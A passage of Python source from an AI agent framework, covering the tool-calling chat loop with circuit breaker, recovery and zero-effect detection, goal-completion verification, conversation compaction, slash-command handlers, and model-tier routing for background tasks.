                    _recall_resp.input_tokens, _recall_resp.output_tokens,
                    conversation_id, "chat", model=resolved_model,
                    cache_read_tokens=_recall_resp.cache_read_tokens,
                    cache_write_tokens=_recall_resp.cache_write_tokens,
                    provider_cost=_recall_resp.provider_cost,
                    attribution=getattr(_recall_resp, "attribution", None),
                )
                return _recall_text

        # Use tool-enabled completion if we have tools
        if tool_defs and self._tool_executor:
            # Fix 4 + 5: install mutation scope + tools_attempted + per-round
            # error counters around the tool loop body. The recovery handler
            # (Fix 1) reads the accumulated `messages` list — same pattern
            # as chat_stream — so silent exhaustion is impossible.
            _tools_attempted: list[str] = []
            self._tools_attempted_this_turn = _tools_attempted
            _round_error_counts: list[int] = []
            _round_total_counts: list[int] = []
            # Per-turn aggregate tool-result budget (insurance) — see the
            # matching block + rationale in chat_stream's tool loop.
            _turn_tool_budget = self._new_turn_tool_budget(
                self._load_tool_result_limits_config(),
            )
            _recovery_rules = self._load_chat_recovery_rules() or {}
            _cb = {
                **self._RECOVERY_DEFAULTS["circuit_breaker"],
                **(_recovery_rules.get("circuit_breaker") or {}),
            }
            _turn_mutations, _mutations_token = install_scope_mutations()

            try:
                messages = list(history)  # copy
                max_rounds = 5

                # The raw results of the latest round, kept for the same
                # reason chat_stream keeps them: when the model's final answer
                # turns out to be no answer, the rescue needs something real to
                # summarize. Without this the non-streaming path — the one the
                # REST route uses — had no way out of an empty or echoed reply.
                last_tool_results: dict[str, object] = {}
                for _ in range(max_rounds):
                    # Tools asked for with request_tools join from this round on.
                    _wider = cloud_tools.widen(tool_defs, _full_tool_defs, self._namespace_resolver())
                    if _wider is not None:
                        tool_defs = _wider
                        valid_tools = {t["name"] for t in tool_defs}
                    response = await self._llm.complete_with_tools(
                        messages=messages,
                        tools=tool_defs,
                        system=_effective_system,
                        **self._tool_round_kwargs(_mkw),
                    )

                    if not response.tool_calls:
                        repair = _protocol_repair.retry(
                            response.content, valid_tools,
                            narrated=bool(_extract_narrated_tool_call(response.content, valid_tools)),
                            execution_pending=bool(_confirm_note and self._has_unconsumed_confirmation(conversation_id, user_message)),
                        )
                        # A zero-tool reply is reviewed for an unverified "done"
                        # claim on a module page, and (2026-11-21) on a local turn
                        # that was offered a tool the message is about: measured
                        # live, a 14B model answered "I have added him to your
                        # contacts" with upsert_contact in hand and no call made.
                        if (
                            repair is None
                            and (_module_context or set(_relevant_names) & valid_tools)
                            and not last_tool_results
                        ):
                            if await self._review_zero_tool_reply(_protocol_repair, user_message, response.content, conversation_id, _mkw):
                                repair = _protocol_repair.retry(response.content, valid_tools, execution_pending=True)
                        if repair is not None:
                            if not repair:
                                notice = protocol_failure_message()
                                await _save_assistant_msg(notice)
                                return notice
                            messages.extend([
                                LLMMessage(role="assistant", content=response.content),
                                LLMMessage(role="user", content=_protocol_repair.instruction),
                            ])
                            continue

                    # Check if LLM wants to use tools
                    if response.tool_calls:
                        # Validate tool names — local models may hallucinate
                        invalid = [tc for tc in response.tool_calls if tc.name not in valid_tools]
                        if invalid:
                            log.warning("Hallucinated tool calls: %s", ", ".join(tc.name for tc in invalid))
                            break  # fall through to basic completion

                        # Append assistant response with raw content
                        messages.append(LLMMessage(role="assistant", content=response.raw_content or response.content))

                        # Execute each tool call and send results back
                        _any_blocked = False
                        _round_errors = 0
                        _round_total = 0
                        for tc in response.tool_calls:
                            log.info("Tool call: %s(%s)", tc.name, json.dumps(tc.input)[:100])
                            _tools_attempted.append(tc.name)  # Fix 4
                            result = await self._execute_tool(
                                tc.name, tc.input,
                                attribution=getattr(response, "attribution", None),
                            )
                            await self._capture_artifact(conversation_id, tc.name, result)
                            await self._record_pulse("tool_use", f"{tc.name}")
                            self._log_activity("tool", "invoked", f"{tc.name}",
                                               {"tool": tc.name, "input_keys": list(tc.input.keys())})
                            # Use "tool" role with tool_call_id (OpenAI/LiteLLM format).
                            # Wire format truncates oversized payloads via the
                            # truncate-and-stash helper; LLM sees a placeholder
                            # with handle id when the result exceeds the inline
                            # budget. Small results pass through unchanged.
                            messages.append(LLMMessage(
                                role="tool",
                                content=self._format_tool_result_for_context(
                                    # Strip the heavy UI payloads FIRST. A deck's
                                    # HTML left in the result crosses the inline
                                    # budget, so the model receives a stash handle
                                    # instead of the path and slide count — and
                                    # then answers from nothing. In chat_stream
                                    # the frame lifter has already popped it and
                                    # this is a no-op; chat() has no frames.
                                    self._strip_frame_payloads(result),
                                    tc.name, turn_budget=_turn_tool_budget,
                                ),
                                tool_call_id=tc.id,
                            ))
                            last_tool_results[tc.name] = result
                            if isinstance(result, dict) and result.get("contract_blocked"):
                                _any_blocked = True
                            _round_total += 1
                            if tool_call_failed(result):
                                _round_errors += 1

                        _round_error_counts.append(_round_errors)
                        _round_total_counts.append(_round_total)

                        # Fix 5: error-fatigue circuit breaker (mirrors chat_stream).
                        _min_rounds = int(_cb.get("min_rounds_before_break", 2))
                        _threshold = float(_cb.get("error_rate_threshold", 0.6))
                        _window = int(_cb.get("window_size_rounds", 2))
                        if len(_round_error_counts) >= _min_rounds and _threshold > 0.0:
                            _win_errors = sum(_round_error_counts[-_window:])
                            _win_total = sum(_round_total_counts[-_window:])
                            if _win_total > 0 and (_win_errors / _win_total) >= _threshold:
                                log.warning(
                                    "chat() circuit breaker fired: error rate %.2f (%d/%d)",
                                    _win_errors / _win_total, _win_errors, _win_total,
                                )
                                _success_total = sum(_round_total_counts) - sum(_round_error_counts)
                                _error_total = sum(_round_error_counts)
                                _recovery_text = ""
                                async for _ch in self._run_chat_recovery(
                                    messages=messages,
                                    system=_effective_system,
                                    trigger="circuit_broken",
                                    tools_attempted=list(_tools_attempted),
                                    success_count=_success_total,
                                    error_count=_error_total,
                                    model=chat_model,
                                ):
                                    _recovery_text += _ch.delta
                                _recovery_text = _sanitize_assistant_text(_recovery_text) or (
                                    "⚠ I attempted multiple tools but they kept failing. Please try again."
                                )
                                await _save_assistant_msg(_recovery_text)
                                return _recovery_text

                        if _any_blocked:
                            _block_msg = (
                                "I can't perform that action — it's blocked by "
                                "your Contract settings. You can change the "
                                "permission in the Contract Editor (Settings → "
                                "Contract) if you'd like to allow it."
                            )
                            await _save_assistant_msg(_block_msg)
                            return _block_msg

                        continue

                    # No tool calls — final response.
                    final_text = _unwrap_answer_envelope(response.content)
                    if last_tool_results and (
                        _is_junk_assistant_text(final_text)
                        or _echoes_tool_result(final_text, last_tool_results)
                    ):
                        # The model produced nothing, or handed back the tool's
                        # own output as its reply. Both leave the user without
                        # an answer to a question the system already has the
                        # material for — so ask for it in words. Mirrors the
                        # rescue chat_stream has had; this path had none.
                        log.info("Answer-shaped failure after tool call — summarizing")
                        _rescue_tool, _rescue_raw = next(iter(last_tool_results.items()))
                        _rescue_json = self._format_tool_result_for_context(
                            self._strip_frame_payloads(_rescue_raw), _rescue_tool
                        )
                        _rescue = await self._llm.complete(
                            messages=list(history) + [
                                LLMMessage(
                                    role="user",
                                    content=(
                                        f"I asked: {user_message}\n\n"
                                        f"The tool `{_rescue_tool}` returned:\n{_rescue_json}\n\n"
                                        "Summarize this result concisely for the user."
                                    ),
                                ),
                            ],
                            system=_effective_system,
                            **_mkw,
                        )
                        _rescued = _unwrap_answer_envelope(_rescue.content)
                        if _rescued and not _is_junk_assistant_text(_rescued):
                            final_text = _rescued
                    final_text = _sanitize_assistant_text(final_text)
                    final_text = await self._apply_reply_hook(final_text, conversation_id)
                    resolved_model = getattr(response, "model", None) or chat_model
                    await _save_assistant_msg(final_text, model=resolved_model)
                    await self._extract_entities(final_text, is_user=False)
                    log.info("Chat (tools): %d in, %d out tokens", response.input_tokens, response.output_tokens)
                    await self._record_cost(
                        response.input_tokens, response.output_tokens, conversation_id, "chat",
                        cache_read_tokens=response.cache_read_tokens, cache_write_tokens=response.cache_write_tokens,
                        provider_cost=response.provider_cost,
                        model=resolved_model,
                        attribution=getattr(response, "attribution", None),
                    )
                    await self._record_pulse("chat", f"Response: {final_text[:80]}")
                    self._log_activity("chat", "responded", f"{user_message[:60]}",
                                       {"tokens_in": response.input_tokens, "tokens_out": response.output_tokens},
                                       importance="low")
                    self._fire_prediction_hook(_user_message_for_prediction, final_text)
                    return final_text

                # Fix 1: round exhaustion — use unified recovery handler
                # with the FULL accumulated `messages` list. Replaces the
                # previous hardcoded "I tried multiple tool calls but
                # couldn't complete. Please try again." fallback that
                # discarded all context and lied to the user.
                if _tools_attempted:
                    log.info(
                        "chat() tool loop exhausted with %d tools across %d rounds — running recovery",
                        len(_tools_attempted), len(_round_total_counts),
                    )
                    _success_total = sum(_round_total_counts) - sum(_round_error_counts)
                    _error_total = sum(_round_error_counts)
                    _recovery_text = ""
                    async for _ch in self._run_chat_recovery(
                        messages=messages,
                        system=_effective_system,
                        trigger="round_exhausted",
                        tools_attempted=list(_tools_attempted),
                        success_count=_success_total,
                        error_count=_error_total,
                        model=chat_model,
                    ):
                        _recovery_text += _ch.delta
                    _recovery_text = _sanitize_assistant_text(_recovery_text) or (
                        "⚠ I attempted multiple tool calls but couldn't complete a summary. Please try again."
                    )
                    await _save_assistant_msg(_recovery_text)
                    return _recovery_text

                # No tools were attempted at all — fall through to basic completion
                _empty_loop_msg = (
                    "⚠ The model didn't reach a final answer. Please try again."
                )
                await _save_assistant_msg(_empty_loop_msg)
                return _empty_loop_msg

            except LLMError:
                raise  # surface to caller with clear reason
            except Exception:
                log.exception("Tool-enabled chat failed, falling back to basic")
            finally:
                # Fix 4: zero-effect detection for chat() (mirrors chat_stream).
                try:
                    if _tools_attempted and _turn_mutations.is_zero_effect():
                        self._log_activity(
                            "llm", "chat_zero_effect",
                            (
                                f"chat() called {len(_tools_attempted)} tool(s) "
                                f"but produced no verifiable effect"
                            ),
                            {
                                "conversation_id": conversation_id,
                                "tools_attempted": _tools_attempted,
                                "vault_writes": _turn_mutations.vault_writes,
                                "successful_tool_calls": _turn_mutations.tool_calls,
                                "graph_triples": _turn_mutations.graph_triples,
                            },
                            importance="high",
                        )
                        if self._decisions:
                            try:
                                await self._decisions.record(
                                    actor="main",
                                    action_type="chat_turn",
                                    action_target="zero_effect",
                                    rationale=(
                                        f"chat() attempted {len(_tools_attempted)} tools "
                                        f"but produced no observable effect"
                                    ),
                                    details={
                                        "tools_attempted": _tools_attempted,
                                        "mutations": _turn_mutations.summary(),
                                    },
                                    result_status="zero_effect",
                                    error_type="empty_result",
                                    triggered_by="user_message",
                                )
                            except Exception:
                                log.debug("Zero-effect decision record failed", exc_info=True)
                except Exception:
                    log.debug("Zero-effect detection failed", exc_info=True)
                reset_scope_mutations(_mutations_token)

        # Fallback: basic completion without tools
        try:
            response = await self._llm.complete(
                messages=history,
                system=_effective_system,
                **_mkw,
            )
        except LLMError:
            raise  # surface to caller with clear reason
        clean = _sanitize_assistant_text(response.content)
        clean = await self._apply_reply_hook(clean, conversation_id)
        resolved_model = getattr(response, "model", None) or chat_model
        await _save_assistant_msg(clean, model=resolved_model)
        await self._record_cost(
            response.input_tokens, response.output_tokens, conversation_id, "chat",
            model=resolved_model,
            cache_read_tokens=response.cache_read_tokens,
            cache_write_tokens=response.cache_write_tokens,
            provider_cost=response.provider_cost,
            attribution=getattr(response, "attribution", None),
        )
        await self._record_pulse("chat", f"Response: {clean[:80]}")
        self._fire_prediction_hook(_user_message_for_prediction, clean)
        return clean

    def _fire_goal_completion_hook(self, conversation_id: str, reply_text: str) -> None:
        """Post-reply completion check for the /goal Ralph loop (pre_verify).

        Hermes v0.18 borrow — completion by evidence, not assertion. Feeds
        the turn's ScopeMutations snapshot into the goal's cumulative
        evidence and, when the reply carries the claim marker, verifies
        the claim (evidence gate + deterministic ``done_when`` checks).
        A rejected claim keeps the goal locked and pushes back on the
        next turn's banner. Fail-soft: never touches the chat path.
        """
        tracker = getattr(self, "_active_goal_tracker", None)
        if tracker is None or not reply_text:
            return
        try:
            from agntspace.activity.decisions import mutation_counter
            muts = mutation_counter()
            snapshot = {
                "vault_writes": getattr(muts, "vault_writes", 0) or 0,
                "tool_calls": getattr(muts, "tool_calls", 0) or 0,
                "graph_triples": getattr(muts, "graph_triples", 0) or 0,
            }
            vault = getattr(self, "_vault", None)
            probe = getattr(vault, "exists", None) if vault is not None else None
            verdict = tracker.observe_turn(  # type: ignore[attr-defined]
                conversation_id, reply_text, snapshot, file_exists=probe,
            )
            if verdict is not None:
                log.info(
                    "active_goal claim %s: %s",
                    verdict.get("verdict"), str(verdict.get("goal_text", ""))[:80],
                )
                if self._activity is not None:
                    with contextlib.suppress(Exception):
                        self._activity.log(  # type: ignore[attr-defined]
                            "chat", f"goal_claim_{verdict.get('verdict')}",
                            f"Goal completion claim {verdict.get('verdict')}: "
                            f"{str(verdict.get('goal_text', ''))[:80]}",
                            {k: v for k, v in verdict.items() if k != "goal_text"},
                            importance="medium",
                        )
        except Exception:
            log.debug("active_goal: completion hook failed", exc_info=True)

    async def compact_conversation(
        self, conversation_id: str, *, keep: str | None = None, source: str = "auto",
    ) -> dict:
        """One compaction pass over a conversation (ARMS Phase 5).

        Uses the conversation's pinned model when it has one, records the
        call's cost under this conversation, and returns the engine's result.
        Raises ``CompactionError`` when a summary was needed and failed."""
        from agntspace.memory import compaction as _compaction

        cfg = _compaction.load_config(self._skill_loader)
        if not cfg:
            return {"compacted": False, "reason": "no_config"}
        # The summarising call spends like a chat turn, so the same budget gate.
        try:
            await self._check_budget()
        except Exception as exc:
            raise _compaction.CompactionError("the LLM budget is used up") from exc
        model: str | None = None
        try:
            model = (await self._memory.get_conversation_model(conversation_id)) or None
        except Exception:
            model = None

        async def _cost(response) -> None:
            resolved_model = getattr(response, "model", None) or model
            await self._record_cost(
                response.input_tokens, response.output_tokens,
                conversation_id=conversation_id, action="compaction",
                model=resolved_model,
                cache_read_tokens=getattr(response, "cache_read_tokens", 0) or 0,
                cache_write_tokens=getattr(response, "cache_write_tokens", 0) or 0,
                provider_cost=getattr(response, "provider_cost", None),
                attribution=getattr(response, "attribution", None),
            )

        return await _compaction.compact(
            self._memory, self._llm, conversation_id, cfg,
            keep=keep, source=source, model=model, record_cost=_cost,
        )

    async def _note_command_reply(self, conversation_id: str, user_message: str) -> str | None:
        """Handle ``/note <skill> <fix>``; None when the message is not one."""
        from agntspace.skills import notes as _notes

        store = getattr(self, "_skill_notes", None)
        cfg = _notes.load_config(self._skill_loader)
        if store is None or not cfg or self._skill_loader is None:
            return None
        names: dict[str, str] = {}
        for skill in getattr(self._skill_loader, "skills", {}).values():
            names[skill.name.lower()] = skill.name
            if getattr(skill, "title", ""):
                names.setdefault(skill.title.lower(), skill.name)
        cmd = _notes.parse_note_command(user_message, cfg, names)
        if cmd is None:
            return None
        if not cmd.skill:
            return _notes.reply(cfg, "unknown" if cmd.asked else "usage", asked=cmd.asked)
        if not cmd.text:
            return _notes.reply(cfg, "empty", skill=cmd.skill)
        note = await store.add(cmd.skill, cmd.text, source="user", conversation_id=conversation_id)
        count = sum(1 for n in await store.list(cmd.skill, statuses=("open",)))
        self._log_activity(
            "skills", "skill_note_added", f"Noted a fix for {cmd.skill}: {cmd.text[:80]}",
            {"skill": cmd.skill, "note_id": note["id"], "conversation_id": conversation_id}, importance="low",
        )
        return _notes.reply(cfg, "saved", skill=cmd.skill, note=cmd.text, count=count)

    async def _calibrate_command_reply(self, conversation_id: str, user_message: str) -> str | None:
        """Handle ``/calibrate``; None when the message is not one."""
        from agntspace.memory import calibrate as cal

        cfg = cal.load_config(self._skill_loader)
        state = getattr(self, "_app_state", None)
        if not cfg or state is None or self._skill_loader is None:
            return None
        names: dict[str, str] = {}
        for skill in getattr(self._skill_loader, "skills", {}).values():
            names[skill.name.lower()] = skill.name
            if getattr(skill, "title", ""):
                names.setdefault(skill.title.lower(), skill.name)
        cmd = cal.parse_calibrate_command(user_message, cfg, names)
        if cmd is None:
            return None
        if not cmd.claim:
            return cal.reply(cfg, "usage")
        store = getattr(state, "calibrations", None)
        if store is None:
            return cal.reply(cfg, "unavailable", reason="calibration is not available")
        try:
            result = await cal.calibrate(
                cfg=cfg, engine=getattr(state, "memory_engine", None), work_queue=getattr(self, "_work_queue", None),
                search=getattr(getattr(self, "_tool_executor", None), "_search", None), skills=self._skill_loader,
                notes=getattr(self, "_skill_notes", None), store=store, claim=cmd.claim, truth=cmd.truth,
                skill=cmd.skill, conversation_id=conversation_id,
            )
        except cal.CalibrationError as exc:
            return cal.reply(cfg, "unavailable", reason=exc.reason)
        self._log_activity(
            "memory", "memory_calibrated", f"Calibrated via chat: NOT TRUE: {result['claim'][:120]}",
            {"correction_id": result["correction_id"], "skill": result["skill"], "note_id": result["note_id"],
             "linked_memories": len(result["linked_memories"]), "conversation_id": conversation_id},
            importance="high",
        )
        return cal.render_done(cfg, result)

    async def draft_skill_revision(self, skill_name: str, skill_md: str, notes: list[dict]) -> tuple[str, str]:
        """Draft a revised SKILL.md applying ``notes`` (``/note``, ARMS Phase 5).

        Returns ``(text, model)``. Goes through the budget gate and records its
        cost; raises ``RevisionError`` when no usable revision came back."""
        from agntspace.skills import notes as _notes

        cfg = _notes.load_config(self._skill_loader)
        if not cfg:
            raise _notes.RevisionError("the skill-notes configuration is missing")
        try:
            await self._check_budget()
        except Exception as exc:
            raise _notes.RevisionError("the LLM budget is used up") from exc
        revised, response = await _notes.draft_revision(self._llm, skill_name, skill_md, notes, cfg)
        resolved_model = getattr(response, "model", None) or getattr(self._llm, "model_name", None) or ""
        await self._record_cost(
            response.input_tokens, response.output_tokens, action="skill_revision",
            model=resolved_model,
            cache_read_tokens=getattr(response, "cache_read_tokens", 0) or 0,
            cache_write_tokens=getattr(response, "cache_write_tokens", 0) or 0,
            provider_cost=getattr(response, "provider_cost", None),
            attribution=getattr(response, "attribution", None),
        )
        return revised, str(resolved_model)

    def _spawn_compaction(self, conversation_id: str | None) -> None:
        """Run an automatic compaction pass off-turn. It only summarises when
        the messages after the last summary near the window, so most calls
        end at a database read. A failed pass is queued for retry."""
        if not conversation_id or conversation_id in self._compaction_inflight:
            return
        self._compaction_inflight.add(conversation_id)

        async def _run() -> None:
            from agntspace.activity.decisions import correlation_scope, new_correlation_id
            from agntspace.memory.compaction import CompactionError

            try:
                with correlation_scope(new_correlation_id("compaction")):
                    result = await self.compact_conversation(conversation_id)
                if result.get("compacted"):
                    self._log_activity(
                        "chat", "conversation_compacted",
                        f"Summarised {result.get('covered_now', 0)} older messages of a conversation",
                        {"conversation_id": conversation_id, **result}, importance="low",
                    )
            except CompactionError as exc:
                log.warning("compaction failed for %s: %s", conversation_id, exc.reason)
                self._log_activity(
                    "chat", "conversation_compaction_failed",
                    f"Could not summarise older messages: {exc.reason}",
                    {"conversation_id": conversation_id, "reason": exc.reason}, importance="medium",
                )
                queue = getattr(self, "_work_queue", None)
                if queue is not None:
                    try:
                        await queue.enqueue("conversation_compact", {"conversation_id": conversation_id})
                    except Exception:
                        log.debug("compaction retry not queued", exc_info=True)
            except Exception:
                log.warning("compaction pass crashed for %s", conversation_id, exc_info=True)
            finally:
                self._compaction_inflight.discard(conversation_id)

        try:
            task = asyncio.create_task(_run())
        except RuntimeError:
            self._compaction_inflight.discard(conversation_id)
            return
        self._compaction_tasks.add(task)
        task.add_done_callback(self._compaction_tasks.discard)

    async def _compact_command_reply(self, conversation_id: str, keep: str, cfg: dict) -> str:
        """Run ``/compact`` and word the reply from the skill YAML."""
        from agntspace.activity.decisions import correlation_scope, new_correlation_id
        from agntspace.memory import compaction as _compaction

        if keep:
            with contextlib.suppress(Exception):
                await self._memory.set_compaction_keep(conversation_id, keep)
        try:
            with correlation_scope(new_correlation_id("compaction")):
                result = await self.compact_conversation(conversation_id, keep=keep or None, source="user")
        except _compaction.CompactionError as exc:
            return _compaction.reply(cfg, "unavailable", reason=exc.reason)
        self._log_activity(
            "chat", "conversation_compact_requested",
            "Asked for the conversation to be compacted" + (f", keeping: {keep}" if keep else ""),
            {"conversation_id": conversation_id, "keep": keep, **result}, importance="medium",
        )
        if not result.get("compacted"):
            return _compaction.reply(cfg, "nothing", count=result.get("pending", 0))
        keep_note = _compaction.reply(cfg, "keep_note", keep=result["keep"]) if result.get("keep") else ""
        return _compaction.reply(
            cfg, "done", count=result.get("covered_now", 0), recent=result.get("recent", 0), keep_note=keep_note,
        )

    def _fire_prediction_hook(
        self, user_message: str, assistant_response: str
    ) -> None:
        """Fire the prediction loop as a background task after a chat response.

        Phase 6E integration: the ``PredictionEngine.chat_hook_post_response``
        method implements the three configurable modes (every_turn / daily /
        every_nth) per ``memory-prediction/config/prediction.yaml``. We call
        it via ``asyncio.create_task`` so the user never waits for it.

        The context_text is the system prompt (summarizes the agent's current
        understanding of the conversation); the observation_text is the user's
        latest message (what the agent should validate predictions against).

        If the prediction engine isn't wired (``app.state.prediction_engine``
        not set, or no running loop), this is a silent no-op.
        """
        prediction_engine = getattr(self, "_prediction_engine", None)
        if prediction_engine is None:
            return
        try:
            context = f"{self._system_prompt[:2000]}\n\nUser: {user_message}\nAssistant: {assistant_response[:500]}"
            # Retain a strong reference to the task so GC can't cancel
            # it mid-flight. add_done_callback discards on completion so
            # the set doesn't grow unboundedly. See Agent.__init__ for
            # why this matters (asyncio stdlib docs explicitly warn).
            task = asyncio.create_task(
                prediction_engine.chat_hook_post_response(
                    context_text=context,
                    observation_text=user_message,
                )
            )
            self._pending_tasks.add(task)
            task.add_done_callback(self._pending_tasks.discard)
        except Exception:
            log.debug("prediction hook fire failed", exc_info=True)

    def _resolve_model(
        self,
        model_tier: str | None,
        *,
        prefer_local: bool = False,
        slot: str | None = None,
        agent_key: str | None = None,
        skill: str | None = None,
    ) -> str | None:
        """Resolve a model tier to a specific model name via model_router.

        ``prefer_local`` is a per-call hint that THIS specific dispatch
        should run on local Ollama if reachable, even when the deployment
        mode is cloud. Honored only when ``routing.honor_prefer_local: true``
        in models.yaml. Used by background tasks (e.g. news-watcher) that
        the user wants to keep local + free.

        ``slot`` / ``agent_key`` / ``skill`` (free-model): optional assignment
        hints forwarded to ``ModelRouter.resolve_for``, which is a backward-
        compatible superset of ``resolve()`` — with the assignments flag off
        (the default) or no hint, ``resolve_for(tier, …)`` == ``resolve(tier)``,
        so this is byte-identical to before. A tier is still REQUIRED: a hint
        layers a per-task model override ON the tier, never substitutes for it,
        so an untiered call keeps returning None (provider uses its default).
        """
        if not (model_tier and self._model_router):
            return None
        # Route through resolve_for ONLY when there's an assignment hint to
        # honor. A plain tiered call (no slot/agent/skill) stays on resolve() so
        # existing callers — e.g. chat_stream's speculative draft/real
        # resolution — are byte-identical (resolve_for with no hint == resolve
        # anyway, but staying on resolve() avoids surprising router stubs that
        # only mock resolve()).
        if (slot or agent_key or skill) and hasattr(self._model_router, "resolve_for"):
            try:
                return self._model_router.resolve_for(
                    model_tier, slot=slot, agent_key=agent_key, skill=skill,
                    prefer_local=prefer_local,
                )
            except TypeError:
                pass  # stale router without resolve_for / its kwargs — degrade
        try:
            return self._model_router.resolve(model_tier, prefer_local=prefer_local)
        except TypeError:
            return self._model_router.resolve(model_tier)

    @skill_cost_dispatch
    async def process_task(
        self,
        task: str,
        context: str = "",
        model_tier: str | None = None,
        *,
        prefer_local: bool = False,
        model: str | None = None,
        max_tokens: int | None = None,
        response_schema: dict | None = None,
        slot: str | None = None,
        agent_key: str | None = None,
        skill: str | None = None,
    ) -> str:
        """Process an internal system task using the agent's full capabilities.

        Like chat() but does NOT save to conversation memory — intended for
        automation tasks (daily briefing, EOD, reflections, memory compaction)
        that should not appear in the user's chat history.

        The agent's full system prompt (identity, skills, memory) is used,
        and tools are available for the agent to call during processing.

        Args:
            model_tier: Optional tier override ("fast", "capable", "reasoning").
                        Background tasks should use "fast" to save costs.
            model: Optional EXACT model name (e.g. "qwen2.5:32b"). When set,
                   bypasses tier→model resolution entirely. Used by high-stakes
                   surfaces (career CV/cover-letter) that want a specific
                   strong local model regardless of the tier table. Empty/None
                   falls back to tier resolution (backward compatible).
            response_schema: Optional JSON schema for API-enforced structured
                   output (P2, 2026-06-11). When set, the tool loop is SKIPPED
                   and the task goes straight to the no-tools completion with
                   the schema attached — a structured-document request is pure
                   generation; ``complete_with_tools`` has no schema support,
                   so routing through the loop would leave the final shape
                   unenforced. Enforcement only fires on structured-output-
                   capable cloud models (provider family gate + the
                   ``structured_outputs:`` kill switch in models.yaml); other
                   targets run byte-identical legacy. A TypeError from a
                   legacy/stub provider without the kwarg is retried without
                   enforcement (established P2 convention).
        """
        import json

        from agntspace.infra.timezone import now_local as _now_local_pt
        from agntspace.llm.base import LLMError
        from agntspace.llm.base import Message as LLMMessage

        # Deterministic date header — process_task callers are background
        # automation (briefing, EOD, reflection, compaction) where the LLM must
        # know the exact date/weekday.  The system prompt has # Current Time in
        # UTC, but fast-tier models often ignore it.  Prepending it to the user
        # message makes it impossible to miss.
        #
        # MUST use now_local() (user's configured timezone), NOT datetime.now()
        # (system local, often UTC on servers). The file path of generated
        # outputs is derived from local_today() — using datetime.now() here
        # creates a window each night where the filename is "tomorrow" while
        # the LLM is told "today" is yesterday, producing dated body content
        # that contradicts the file's own date. See briefing fix 2026-05-23.

        _now = _now_local_pt()
        date_header = f"TODAY: {_now.strftime('%A, %B %d, %Y')} (local time)\n\n"

        # Build the user message from task + context
        if context:
            user_content = f"{date_header}{context}\n\n---\n\n{task}"
        else:
            user_content = f"{date_header}{task}"

        messages = [LLMMessage(role="user", content=user_content)]

        # Resolve model tier to specific model name (e.g., "fast" → "claude-haiku-4-5").
        # An explicit `model=` override wins — high-stakes surfaces (career docs)
        # pin a specific strong local model regardless of the tier table.
        resolved_model = (model.strip() if isinstance(model, str) and model.strip() else None) or (
            self._resolve_model(
                model_tier, prefer_local=prefer_local,
                slot=slot, agent_key=agent_key, skill=skill,
            )
        )
        # Optional output-length override. None → provider default (4096).
        # High-stakes surfaces (career CV/cover-letter) raise this so a
        # complete multi-section document isn't silently truncated.
        _max_tokens_kw: dict[str, int] = (
            {"max_tokens": int(max_tokens)} if isinstance(max_tokens, int) and max_tokens > 0 else {}
        )
        # P2 (2026-06-11): structured-output schema kwarg, spread onto the
        # no-tools completion only. Non-dict / empty values are ignored so a
        # caller passing garbage degrades to legacy rather than crashing.
        _schema_kw: dict[str, object] = (
            {"response_schema": response_schema}
            if isinstance(response_schema, dict) and response_schema
            else {}
        )

        # Sprint β (2026-05-11): compose stable prefix + fresh volatile suffix
        # for this call. Background process_task callers (daily cycle, EOD,
        # reflection, memory consolidation) benefit from seeing CURRENT
        # active tasks + today's journal + today's activity instead of a
        # snapshot frozen at the last identity-file mtime change.
        # H1 (free-model): one model-aware decision for BOTH the prompt size and
        # tool inclusion, keyed on the RESOLVED model's tool-calling capability
        # rather than the global llm.mode. Default path (no assignment / flag
        # off): resolved_model is the active model, so the profile matches the
        # mode → byte-identical to before. A slot routing a weak model in cloud
        # mode → condensed prompt + tools dropped (small models choke on the
        # 30-50k full prompt and hallucinate tool JSON). Fail-soft to the legacy
        # mode-based decision.
        _prompt_profile = {"condensed": self._local_mode, "include_tools": not self._local_mode}
        _router = self._model_router
        if _router is not None and hasattr(_router, "prompt_profile_for"):
            try:
                _prompt_profile = _router.prompt_profile_for(model=resolved_model, tier=model_tier)
            except Exception:
                pass

        # Compose the system prompt — force the CONDENSED build when a non-local
        # agent resolved a weak model (local mode already returns the condensed
        # prompt). Background process_task callers (daily cycle, EOD, reflection,
        # memory consolidation) benefit from seeing CURRENT active tasks +
        # today's journal + today's activity regardless of prompt size.
        _effective_system = await self._compose_system_prompt(
            force_condensed=bool(_prompt_profile["condensed"]) and not self._local_mode,
        )

        # No budget gate here — process_task is called by background automation
        # (daily cycle, reflections, memory compaction) where a hard crash would
        # break the pipeline.  Budget enforcement is on interactive paths only
        # (chat, chat_stream).  Background callers already have retry/queue.

        tool_defs = None
        if self._registry and self._tool_executor and bool(_prompt_profile["include_tools"]):
            tool_defs = self._registry.get_contract_filtered_definitions()
            # Same budget chat and chat_stream apply. process_task is where the
            # daily cycle, reflections and memory compaction run — all of them
            # background, all of them able to resolve a local model, and until
            # 2026-09-12 all of them sent the full ~33,800-token schema to it.
            tool_defs = self._budget_tools_for_local(resolved_model, tool_defs)
        # Cloud task runs: only the namespaces the task is about, plus
        # request_tools for the rest ([agent] narrow_cloud_tools).
        _full_tool_defs = tool_defs
        tool_defs = await self._narrow_tools_for_cloud(
            resolved_model, task, tool_defs, skip=bool(agent_key),
        )
        valid_tools = {t["name"] for t in tool_defs} if tool_defs else set()

        # P2: a response_schema request bypasses the tool loop entirely — the
        # caller is asking for a pure structured document; the loop's final
        # no-tool-calls round would come from complete_with_tools, which has
        # no schema support, leaving the shape unenforced.
        if tool_defs and self._tool_executor and not _schema_kw:
            # Fix 4 + 5 for process_task: mutation scope + tools_attempted +
            # circuit breaker. process_task is the most-critical place to
            # detect zero-effect because background callers (daily cycle,
            # reflection, memory consolidation) generate vault content based
            # on the returned string — silent failure here corrupts memory.
            from agntspace.activity.decisions import (
                install_scope_mutations as _install_pt_mutations,
            )
            from agntspace.activity.decisions import (
                reset_scope_mutations as _reset_pt_mutations,
            )

            _pt_tools_attempted: list[str] = []
            _pt_round_error_counts: list[int] = []
            _pt_round_total_counts: list[int] = []
            # Per-turn aggregate tool-result budget (insurance) — same as the
            # interactive chat paths; background automation turns can also pile
            # tool results into one context.
            _pt_turn_tool_budget = self._new_turn_tool_budget(
                self._load_tool_result_limits_config(),
            )
            _pt_recovery_rules = self._load_chat_recovery_rules() or {}
            _pt_cb = {
                **self._RECOVERY_DEFAULTS["circuit_breaker"],
                **(_pt_recovery_rules.get("circuit_breaker") or {}),
            }
            _pt_mutations, _pt_mutations_token = _install_pt_mutations()

            try:
                max_rounds = 5
                for _ in range(max_rounds):
                    # Tools asked for with request_tools join from this round on.
